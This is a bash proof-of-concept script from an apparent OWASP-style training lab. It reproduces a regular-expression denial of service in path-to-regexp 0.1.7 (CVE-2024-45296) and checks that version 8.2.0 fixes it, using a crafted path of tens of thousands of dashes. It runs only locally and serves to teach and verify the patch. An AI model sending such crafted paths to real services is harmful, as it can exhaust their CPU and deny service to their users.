#!/usr/bin/env bash
# ARES OWASP Lab 011 — ReDoS in path-to-regexp (CVE-2024-45296) — reproducible PoC
# Observable side effect: a single crafted path makes the REAL path-to-regexp
# 0.1.7 matcher burn CPU for seconds (catastrophic backtracking), while the
# benign path matches instantly. The fixed app (v8.2.0) handles the SAME crafted
# path in well under a millisecond.
#
# Component fixture: uses the REAL library at two pinned versions. If a version
# is missing this installs it from npm (build-dependency fetch; node_modules is
# gitignored). No server, no network traffic in the measurement itself — pure
# local CPU timing. Benign by design: the attack input is bounded (~80k chars,
# ~1-3s), never an unbounded hang. Idempotent.
set -euo pipefail
cd "$(dirname "$0")"
ATTACK_N="${ATTACK_N:-80000}"

ensure() { # $1 = src|fixed
  if [ ! -d "$1/node_modules/path-to-regexp" ]; then
    echo "-- installing pinned path-to-regexp for $1/ (one-time)..."
    ( cd "$1" && npm install --no-audit --no-fund --loglevel=error >/tmp/ares011_npm_"$1".log 2>&1 ) \
      || { echo "npm install failed for $1"; cat /tmp/ares011_npm_"$1".log; exit 1; }
  fi
}
ensure src
ensure fixed

getms() { echo "$1" | sed -n 's/^MS=//p'; }

echo
echo "== [VULNERABLE] src/app.js (path-to-regexp 0.1.7) =="
echo "-- Benign path '/london-paris':"
OUT=$(MATCH_PATH='/london-paris' node src/app.js); echo "$OUT" | grep -v '^MS='
BENIGN_MS=$(getms "$OUT")
echo "-- Malicious path '/' + '-'x${ATTACK_N} + '/x':"
OUT=$(ATTACK_N="$ATTACK_N" node src/app.js); echo "$OUT" | grep -v '^MS='
VULN_MS=$(getms "$OUT")
echo "   (benign ${BENIGN_MS} ms  vs  malicious ${VULN_MS} ms)"

echo
echo "== [FIXED] fixed/app.js (path-to-regexp 8.2.0) =="
echo "-- Same malicious path:"
OUT=$(ATTACK_N="$ATTACK_N" node fixed/app.js); echo "$OUT" | grep -v '^MS='
FIX_MS=$(getms "$OUT")
echo "-- Benign path still matches:"
MATCH_PATH='/london-paris' node fixed/app.js | grep -v '^MS='

echo
if [ "$VULN_MS" -gt 400 ] && [ "$FIX_MS" -lt 100 ]; then
  echo ">>> ReDoS CONFIRMED: 0.1.7 spent ${VULN_MS} ms on one crafted path;"
  echo "    upgraded 8.2.0 handled the identical input in ${FIX_MS} ms."
  echo ">>> FIX VERIFIED: component upgrade removes the catastrophic backtracking."
else
  echo ">>> inconclusive (vuln=${VULN_MS}ms fixed=${FIX_MS}ms); raise ATTACK_N and retry"
  exit 1
fi
